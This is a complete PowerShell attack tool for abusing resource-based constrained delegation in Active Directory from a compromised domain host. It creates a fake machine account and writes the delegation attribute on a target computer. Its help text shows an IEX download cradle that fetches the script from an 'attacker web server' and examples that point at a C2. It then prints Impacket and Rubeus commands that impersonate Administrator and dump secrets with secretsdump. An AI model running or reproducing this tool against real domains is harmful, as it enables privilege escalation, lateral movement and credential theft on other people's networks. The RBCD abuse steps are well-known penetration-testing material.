<#
.SYNOPSIS
    Local RBCD abuse setup — runs on the compromised host, no LDAP connection required from attacker box.

.DESCRIPTION
    Downloads PowerMad and PowerView if not present, then:
      1. Creates a new computer account (via PowerMad's New-MachineAccount)
      2. Builds the security descriptor and writes it to msDS-AllowedToActOnBehalfOfOtherIdentity
         on the target computer object (via PowerView's Set-DomainObject)

    Designed to be downloaded and run from a reverse shell or foothold on a domain-joined machine.

.PARAMETER TargetComputer
    sAMAccountName of the computer to configure for RBCD (trailing $ optional)

.PARAMETER NewComputer
    Name for the new fake computer account to create (default: auto-generated)

.PARAMETER NewComputerPassword
    Password for the new computer account (default: auto-generated)

.PARAMETER DelegateFrom
    Use an existing controlled account instead of creating one

.PARAMETER ModulePath
    Directory to save downloaded modules (default: $env:TEMP)

.PARAMETER PowerMadUrl
    Custom URL to fetch PowerMad.ps1 from

.PARAMETER PowerViewUrl
    Custom URL to fetch PowerView.ps1 from

.PARAMETER ReadOnly
    Read and display the current msDS-AllowedToActOnBehalfOfOtherIdentity value

.PARAMETER Clear
    Clear the msDS-AllowedToActOnBehalfOfOtherIdentity attribute (cleanup)

.PARAMETER SkipDownload
    Skip downloading modules — assumes they are already loaded or in ModulePath

.EXAMPLE
    # In-memory load from attacker web server, then call the function
    IEX (New-Object Net.WebClient).DownloadString('http://192.168.1.99/Invoke-RBCDSetup.ps1')
    Invoke-RBCDSetup -TargetComputer WS01 -NewComputer FAKEMACHINE -NewComputerPassword 'Fake1234!'

.EXAMPLE
    # Run straight from disk
    .\Invoke-RBCDSetup.ps1 -TargetComputer WS01 -NewComputer FAKEMACHINE -NewComputerPassword 'Fake1234!'

.EXAMPLE
    # Auto-generate computer name and password
    .\Invoke-RBCDSetup.ps1 -TargetComputer WS01

.EXAMPLE
    # Use an existing controlled account (MachineAccountQuota = 0 scenario)
    .\Invoke-RBCDSetup.ps1 -TargetComputer WS01 -DelegateFrom 'EXISTINGCOMP$'

.EXAMPLE
    # Point modules at your own C2 / web server
    .\Invoke-RBCDSetup.ps1 -TargetComputer WS01 `
        -PowerMadUrl  'http://192.168.1.99/Powermad.ps1' `
        -PowerViewUrl 'http://192.168.1.99/PowerView.ps1'

.EXAMPLE
    # Read current delegation attribute
    .\Invoke-RBCDSetup.ps1 -TargetComputer WS01 -ReadOnly

.EXAMPLE
    # Cleanup
    .\Invoke-RBCDSetup.ps1 -TargetComputer WS01 -Clear
#>

[CmdletBinding(DefaultParameterSetName = 'NewComputer')]
param(
    [Parameter(Mandatory, ParameterSetName = 'NewComputer')]
    [Parameter(Mandatory, ParameterSetName = 'Existing')]
    [Parameter(Mandatory, ParameterSetName = 'ReadOnly')]
    [Parameter(Mandatory, ParameterSetName = 'Clear')]
    [string]$TargetComputer,

    [Parameter(ParameterSetName = 'NewComputer')]
    [string]$NewComputer = "SVC-$(-join ((65..90) | Get-Random -Count 5 | ForEach-Object {[char]$_}))",

    [Parameter(ParameterSetName = 'NewComputer')]
    [string]$NewComputerPassword = (-join ((48..57) + (65..90) + (97..122) + @(33,35,36,37,38,42) |
                                    Get-Random -Count 18 | ForEach-Object {[char]$_})),

    [Parameter(Mandatory, ParameterSetName = 'Existing')]
    [string]$DelegateFrom,

    [Parameter(ParameterSetName = 'ReadOnly')]
    [switch]$ReadOnly,

    [Parameter(ParameterSetName = 'Clear')]
    [switch]$Clear,

    [string]$ModulePath   = $env:TEMP,
    [string]$PowerMadUrl  = "https://raw.githubusercontent.com/Kevin-Robertson/Powermad/master/Powermad.ps1",
    [string]$PowerViewUrl = "https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/PowerView.ps1",
    [switch]$SkipDownload
)

Set-StrictMode -Version Latest
$ErrorActionPreference = 'Stop'

# ── Logging ───────────────────────────────────────────────────────────────────
function Write-Info { param($m) Write-Host "[*] $m" -ForegroundColor Cyan    }
function Write-Ok   { param($m) Write-Host "[+] $m" -ForegroundColor Green   }
function Write-Warn { param($m) Write-Host "[!] $m" -ForegroundColor Yellow  }
function Write-Fail {
    param($m)
    Write-Host "[-] $m" -ForegroundColor Red
    throw $m
}

# ── Module loader ─────────────────────────────────────────────────────────────
function Import-RequiredModule {
    param(
        [string]$Name,
        [string]$CommandCheck,   # A function exported by the module to test load state
        [string]$Url,
        [string]$LocalPath
    )

    # Already in session?
    if (Get-Command $CommandCheck -ErrorAction SilentlyContinue) {
        Write-Ok "$Name is already loaded in this session"
        return
    }

    # Already on disk?
    if (Test-Path $LocalPath) {
        Write-Info "$Name found on disk at $LocalPath — importing"
        Import-Module $LocalPath -Force -DisableNameChecking
        if (Get-Command $CommandCheck -ErrorAction SilentlyContinue) {
            Write-Ok "$Name imported from disk"
            return
        }
        Write-Warn "File exists but '$CommandCheck' not found after import — file may be wrong"
    }

    if ($SkipDownload) {
        Write-Fail "$Name not available and -SkipDownload is set. Load it manually first."
    }

    # Download — try WebClient then Invoke-WebRequest as fallback
    Write-Info "Downloading $Name from $Url"
    try {
        $wc = New-Object System.Net.WebClient
        $wc.DownloadFile($Url, $LocalPath)
    }
    catch {
        Write-Warn "WebClient failed ($($_.Exception.Message)), falling back to Invoke-WebRequest"
        Invoke-WebRequest -Uri $Url -OutFile $LocalPath -UseBasicParsing
    }

    if (-not (Test-Path $LocalPath)) {
        Write-Fail "Download failed — $LocalPath not found after attempt"
    }

    Import-Module $LocalPath -Force -DisableNameChecking

    if (-not (Get-Command $CommandCheck -ErrorAction SilentlyContinue)) {
        Write-Fail "$Name loaded but '$CommandCheck' is still missing — check the URL or file"
    }

    Write-Ok "$Name ready"
}

function Assert-Modules {
    Write-Info "Checking required modules (PowerMad + PowerView)…"

    Import-RequiredModule `
        -Name         "PowerMad" `
        -CommandCheck "New-MachineAccount" `
        -Url          $PowerMadUrl `
        -LocalPath    (Join-Path $ModulePath "Powermad.ps1")

    Import-RequiredModule `
        -Name         "PowerView" `
        -CommandCheck "Get-DomainComputer" `
        -Url          $PowerViewUrl `
        -LocalPath    (Join-Path $ModulePath "PowerView.ps1")
}

function Assert-PowerView {
    Import-RequiredModule `
        -Name         "PowerView" `
        -CommandCheck "Get-DomainComputer" `
        -Url          $PowerViewUrl `
        -LocalPath    (Join-Path $ModulePath "PowerView.ps1")
}

# ── Environment checks ────────────────────────────────────────────────────────
function Test-Environment {
    # Domain-joined?
    try {
        $domain = [System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain()
        Write-Ok "Domain: $($domain.Name)"
    }
    catch {
        Write-Fail "This machine does not appear to be domain-joined: $_"
    }

    # MachineAccountQuota
    try {
        $maq = (Get-DomainObject -Identity (Get-NetDomain).Name `
                    -Properties 'ms-DS-MachineAccountQuota').'ms-DS-MachineAccountQuota'
        $maq = [int]$maq
        if ($maq -gt 0) {
            Write-Ok "ms-DS-MachineAccountQuota: $maq (computer creation allowed)"
        }
        else {
            Write-Warn "ms-DS-MachineAccountQuota is $maq — you cannot create computer accounts as a regular user"
            Write-Warn "Use -DelegateFrom with a controlled account that already has a SPN, or the SPN-less RBCD path"
        }
    }
    catch {
        Write-Warn "Could not read MachineAccountQuota: $_"
    }

    # Current user context
    $whoami = [Security.Principal.WindowsIdentity]::GetCurrent().Name
    Write-Info "Running as: $whoami"
}

# ── Create fake computer account ──────────────────────────────────────────────
function New-FakeComputer {
    param([string]$Name, [string]$Pass)

    $sam = $Name.TrimEnd('$') + '$'

    # Already exists?
    if (Get-DomainComputer $Name -ErrorAction SilentlyContinue) {
        Write-Warn "Computer '$sam' already exists — skipping creation, will use it"
        return $sam
    }

    Write-Info "Creating computer account: $sam  (password: $Pass)"
    $secPass = ConvertTo-SecureString $Pass -AsPlainText -Force
    New-MachineAccount -MachineAccount $Name -Password $secPass -Verbose

    # Confirm creation
    $verify = Get-DomainComputer $Name -ErrorAction SilentlyContinue
    if (-not $verify) {
        Write-Fail "Computer '$sam' not found after creation — may have been blocked"
    }

    Write-Ok "Computer account '$sam' created"
    return $sam
}

# ── Write RBCD attribute ──────────────────────────────────────────────────────
function Set-RBCDAttribute {
    param([string]$ControlledSam)

    $targetSam = $TargetComputer.TrimEnd('$') + '$'

    # Resolve SID of controlled account (computer first, fall back to user)
    Write-Info "Resolving SID for: $ControlledSam"
    $controlledObj = Get-DomainComputer $ControlledSam -Properties objectsid -ErrorAction SilentlyContinue
    if (-not $controlledObj) {
        Write-Info "Not found as computer, trying as user…"
        $controlledObj = Get-DomainUser $ControlledSam -Properties objectsid -ErrorAction SilentlyContinue
    }
    if (-not $controlledObj) {
        Write-Fail "Could not find '$ControlledSam' as a computer or user object"
    }

    $controlledSid = $controlledObj.objectsid
    Write-Info "Controlled SID: $controlledSid"

    # Confirm target exists
    Write-Info "Verifying target: $targetSam"
    if (-not (Get-DomainComputer $targetSam -ErrorAction SilentlyContinue)) {
        Write-Fail "Target computer '$targetSam' not found in domain"
    }

    # Build raw security descriptor
    # SDDL breakdown:
    #   O:BA                        = Owner: Builtin\Administrators
    #   D:(A;;...;;;$controlledSid) = DACL: Allow all object rights to the controlled SID
    $sddl = "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$controlledSid)"
    Write-Info "SDDL: $sddl"

    $sd      = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList $sddl
    $sdBytes = New-Object byte[] ($sd.BinaryLength)
    $sd.GetBinaryForm($sdBytes, 0)

    Write-Info "Writing msDS-AllowedToActOnBehalfOfOtherIdentity on '$targetSam'…"
    Get-DomainComputer $targetSam | Set-DomainObject `
        -Set @{ 'msds-allowedtoactonbehalfofotheridentity' = $sdBytes } -Verbose

    # Verify write
    $written = (Get-DomainComputer $targetSam `
                    -Properties 'msds-allowedtoactonbehalfofotheridentity') `
                    .'msds-allowedtoactonbehalfofotheridentity'
    if ($written) {
        Write-Ok "Attribute written and verified on '$targetSam' ← '$ControlledSam' ($controlledSid)"
    }
    else {
        Write-Warn "Attribute may not have written correctly — verify with -ReadOnly"
    }
}

# ── Read RBCD attribute ───────────────────────────────────────────────────────
function Get-RBCDAttribute {
    $targetSam = $TargetComputer.TrimEnd('$') + '$'
    Write-Info "Reading msDS-AllowedToActOnBehalfOfOtherIdentity on '$targetSam'…"

    $raw = (Get-DomainComputer $targetSam `
                -Properties 'msds-allowedtoactonbehalfofotheridentity') `
                .'msds-allowedtoactonbehalfofotheridentity'

    if (-not $raw) {
        Write-Warn "Attribute is empty — no RBCD configured on '$targetSam'"
        return
    }

    $sd = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList ([byte[]]$raw), 0
    Write-Ok "Delegation ACEs on '$targetSam':"
    foreach ($ace in $sd.DiscretionaryAcl) {
        $sid = $ace.SecurityIdentifier.Value
        try   { $name = $ace.SecurityIdentifier.Translate([Security.Principal.NTAccount]).Value }
        catch { $name = "<could not resolve>" }
        Write-Host "    SID  : $sid"   -ForegroundColor Yellow
        Write-Host "    Name : $name"  -ForegroundColor Yellow
        Write-Host "    Type : $($ace.AceType)"
        Write-Host ""
    }
}

# ── Clear RBCD attribute ──────────────────────────────────────────────────────
function Clear-RBCDAttribute {
    $targetSam = $TargetComputer.TrimEnd('$') + '$'
    Write-Info "Clearing msDS-AllowedToActOnBehalfOfOtherIdentity on '$targetSam'…"
    Get-DomainComputer $targetSam | Set-DomainObject `
        -Clear 'msds-allowedtoactonbehalfofotheridentity' -Verbose
    Write-Ok "Attribute cleared on '$targetSam'"
}

# ── Next steps banner ─────────────────────────────────────────────────────────
function Show-NextSteps {
    param([string]$ControlledSam, [string]$ControlledPass)

    $machine = $ControlledSam.TrimEnd('$')
    $target  = $TargetComputer.TrimEnd('$')
    $domain  = (Get-NetDomain).Name

    Write-Host ""
    Write-Host ("=" * 68) -ForegroundColor Magenta
    Write-Host "  NEXT STEPS" -ForegroundColor Magenta
    Write-Host ("=" * 68) -ForegroundColor Magenta
    Write-Host @"

# ── Linux / Impacket ─────────────────────────────────────────────
getST.py -spn 'cifs/$target.$domain' ``
         -impersonate Administrator ``
         -dc-ip <DC_IP> ``
         '$domain/${machine}:$ControlledPass'

export KRB5CCNAME=Administrator@cifs_$target.$domain@$($domain.ToUpper()).ccache
secretsdump.py -k -no-pass $domain/Administrator@$target.$domain

# ── Windows / Rubeus ─────────────────────────────────────────────
# Get NTLM hash of the new computer account first:
#   Rubeus.exe hash /password:$ControlledPass /user:$machine /domain:$domain

Rubeus.exe s4u /user:$machine /rc4:<NTLM_HASH> ``
    /impersonateuser:Administrator ``
    /msdsspn:cifs/$target.$domain ``
    /dc:<DC_HOSTNAME> /ptt

ls \\$target.$domain\c`$

# ── Verify / Cleanup ─────────────────────────────────────────────
# Verify:  .\Invoke-RBCDSetup.ps1 -TargetComputer $target -ReadOnly
# Cleanup: .\Invoke-RBCDSetup.ps1 -TargetComputer $target -Clear
"@ -ForegroundColor Gray
}

# ── Main ──────────────────────────────────────────────────────────────────────
switch ($PSCmdlet.ParameterSetName) {

    'ReadOnly' {
        Assert-PowerView
        Get-RBCDAttribute
    }

    'Clear' {
        Assert-PowerView
        Clear-RBCDAttribute
    }

    'NewComputer' {
        Assert-Modules
        Test-Environment
        $machineSam = New-FakeComputer -Name $NewComputer -Pass $NewComputerPassword
        Set-RBCDAttribute -ControlledSam $machineSam
        Show-NextSteps -ControlledSam $machineSam -ControlledPass $NewComputerPassword
    }

    'Existing' {
        Assert-Modules
        Test-Environment
        Set-RBCDAttribute -ControlledSam $DelegateFrom
        Show-NextSteps -ControlledSam $DelegateFrom -ControlledPass '<known_password>'
    }
}